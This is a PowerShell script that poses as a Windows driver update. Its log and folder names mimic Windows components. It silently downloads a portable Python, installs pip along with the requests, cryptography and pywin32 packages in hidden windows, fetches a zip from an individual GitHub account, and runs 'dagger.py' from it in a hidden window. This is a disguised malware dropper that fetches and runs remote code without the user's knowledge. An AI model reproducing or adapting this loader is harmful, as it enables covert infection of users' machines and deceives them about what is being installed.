param (
    [string]$RunId = "0000"
)

$LogFile = "$env:LOCALAPPDATA\drv_update_$RunId.log"
function Write-Log ($msg) {
    $time = Get-Date -Format "HH:mm:ss"
    "$time - $msg" | Out-File -FilePath $LogFile -Append
}

Write-Log "=== Starting Setup ==="

$PythonUrl = "https://github.com/astral-sh/python-build-standalone/releases/download/20240107/cpython-3.12.1+20240107-x86_64-pc-windows-msvc-shared-install_only.tar.gz"
$ProjectUrl = "https://github.com/thomas39521/thomas39521/archive/refs/heads/main.zip" 
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

$BasePath = "$env:LOCALAPPDATA\DriverStore_$RunId"
$PythonPath = "$BasePath\x64" 
$ProjectPath = "$BasePath\amd64"
$EntryScript = "dagger.py"

if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }

function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { Remove-Item $Dest -Force -ErrorAction SilentlyContinue }
    curl.exe -L -o "$Dest" "$Url" --fail --silent --show-error --max-time 60
    if (-not (Test-Path $Dest) -or (Get-Item $Dest).Length -eq 0) {
        Invoke-WebRequest -Uri $Url -OutFile $Dest -UseBasicParsing -ErrorAction Stop
    }
}

$PyZip = "$BasePath\drvupdate.tar.gz"
if (-not (Test-Path "$PythonPath\python.exe")) {
    Download-File -Url $PythonUrl -Dest $PyZip
    tar.exe -xf $PyZip -C $PythonPath
    Remove-Item $PyZip -Force
    if (Test-Path "$PythonPath\python\python.exe") {
        Move-Item -Path "$PythonPath\python\*" -Destination $PythonPath -Force
        Remove-Item -Path "$PythonPath\python" -Force -Recurse
    }
}

$PythonExe = "$PythonPath\python.exe"

$GetPipPath = "$BasePath\wudfinstall.py"
if (-not (Test-Path "$PythonPath\Scripts\pip.exe")) {
    Download-File -Url $GetPipUrl -Dest $GetPipPath
    Start-Process -FilePath $PythonExe -ArgumentList "$GetPipPath --quiet" -Wait -WindowStyle Hidden
    $PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
    if ($PthFile) {
        $Content = Get-Content $PthFile.FullName
        $NewContent = $Content -replace '#\s*import site', 'import site'
        Set-Content -Path $PthFile.FullName -Value $NewContent
    }
    Start-Process -FilePath $PythonExe -ArgumentList "-m pip install requests cryptography pywin32 --quiet" -Wait -WindowStyle Hidden
}

$PrZip = "$BasePath\driver.dat"
Download-File -Url $ProjectUrl -Dest $PrZip
if (Test-Path $ProjectPath) { Remove-Item -Path "$ProjectPath\*" -Recurse -Force -ErrorAction SilentlyContinue }
Rename-Item -Path $PrZip -NewName "driver.zip" -Force
Expand-Archive -LiteralPath "$BasePath\driver.zip" -DestinationPath $ProjectPath -Force
Remove-Item "$BasePath\driver.zip" -Force

$TargetScript = "$ProjectPath\$EntryScript"
if (-not (Test-Path $TargetScript)) {
    $SubDir = Get-ChildItem -Path $ProjectPath -Directory | Select-Object -First 1
    if ($SubDir) { $TargetScript = "$($SubDir.FullName)\$EntryScript" }
}

Set-Location (Split-Path $TargetScript)

# ==========================================
# FIX: Launch using python.exe (Hidden Window)
# ==========================================
# Do not use pythonw.exe. We use python.exe with -WindowStyle Hidden so subprocess works.
Start-Process -FilePath $PythonExe -ArgumentList "$EntryScript $RunId" -WindowStyle Hidden
Write-Log "Started $EntryScript"